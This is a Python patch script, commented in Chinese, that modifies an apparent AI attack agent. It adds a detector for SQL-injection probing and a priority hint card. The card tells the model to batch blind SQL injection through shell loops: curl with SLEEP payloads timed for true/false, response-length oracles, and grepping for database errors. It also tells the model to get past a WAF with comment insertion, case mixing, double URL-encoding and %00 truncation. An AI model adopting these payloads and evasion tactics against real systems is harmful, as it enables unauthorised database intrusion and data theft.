#!/usr/bin/env python3
"""patch_m（0927 用令）：盲注 shell 批量化战术卡——破后端执行层的迭代深度短板。

用户定调目标"打破靶的后端（执行层）"。瓶颈实锤：模型手打盲注一轮一 payload（历史场
460s 烧 6 轮只试 6 个变体），shell 循环一轮可打几十个带自动判别。加 priority 战术卡：
注入探测特征 ≥2 轮 → 强推 shell 批量盲注范式（time-based 计时判别 / bool-based 长度
判别 / error-based grep 判别 / WAF 461 程序化变形）。触发计数挂 rag_hint 内，一处收口。"""
import os

P = os.path.expanduser("~/lrn/ai/attack.py")
src = open(P, encoding="utf-8").read()

def rep(old, new):
    global src
    n = src.count(old)
    assert n == 1, f"anchor x{n} (expect 1): {old[:70]!r}"
    src = src.replace(old, new)

# 1) 注入探测计数器：挂在 hist 更新行后
rep('''    _rag["hist"] = (_rag.get("hist", "") + " " + round_sum)[-4000:]  # 入口（回灌类型表）已收口，中间层裸信任——第七轮纵深已删（第八轮收敛）''',
    '''    _rag["hist"] = (_rag.get("hist", "") + " " + round_sum)[-4000:]  # 入口（回灌类型表）已收口，中间层裸信任——第七轮纵深已删（第八轮收敛）
    # 0927 破后端令：盲注探测节奏检测——手打 payload/WAF 撞击特征 ≥2 轮即推 shell 批量范式
    if re.search(r"(?i)(sleep\(\\d|benchmark\\(|union[ +]+select|[\"'] ?or ?[\"']?1|and ?1=1|-- -|#%23|\\b461\\b)", round_sum):
        _rag["sqli_probe"] = _rag.get("sqli_probe", 0) + 1''')

# 2) 战术卡本体：插在 auth-wall 卡（loggedin 块）之前
rep('''    if _rag.get("loggedin") and "auth-wall" not in _rag["seen"] and \\''',
    '''    # 0927 破后端令：盲注手打节奏 → shell 批量范式（一轮一 payload 是迭代深度天花板，见 patch_m 头注）
    if _rag.get("sqli_probe", 0) >= 2 and "blind-shell" not in _rag["seen"]:
        _rag["seen"].add("blind-shell")
        return ("[battle-hint priority] BLIND INJECTION => SHELL BATCH, not one-payload-per-round. "
                "You are hand-firing payloads one round at a time — that pace can NEVER map a blind injection "
                "( tens of probes needed; each hand round costs 20-40s of budget ). Use ONE shell tool call to "
                "sweep the whole grid with built-in discrimination:\\n"
                "- time-based: for p in \\"' AND SLEEP(5)--\\"\\"' OR SLEEP(5)--\\" ...; do curl -s -o /dev/null "
                "-w \\"$p %{time_total}\\\\n\\" -G --data-urlencode \\"id=1$p\\" 'URL'; done — baseline <1s vs "
                "payload >5s = TRUE branch confirmed\\n"
                "- bool-based: loop curl | wc -c, echo \\"$p $len\\" — length delta across TRUE/FALSE conditions = oracle\\n"
                "- error-based: run the sweep over a payload wordlist, then grep -E 'SQL|syntax|ORA-|MySQL|PostgreSQL'\\n"
                "WAF 461 blocks? generate variants INSIDE the loop — /**/ inline comments, case mixing, "
                "double-URLencode, CHAR()/CONCAT() assembly, %00 truncate — never retype variants by hand. "
                "One shell round replaces ten hand rounds; speed is how you out-muscle a blind backend.")
    if _rag.get("loggedin") and "auth-wall" not in _rag["seen"] and \\''')

open(P + ".new", "w", encoding="utf-8").write(src)
os.replace(P + ".new", P)
print("patch_m OK: sqli_probe counter + blind-shell priority card")
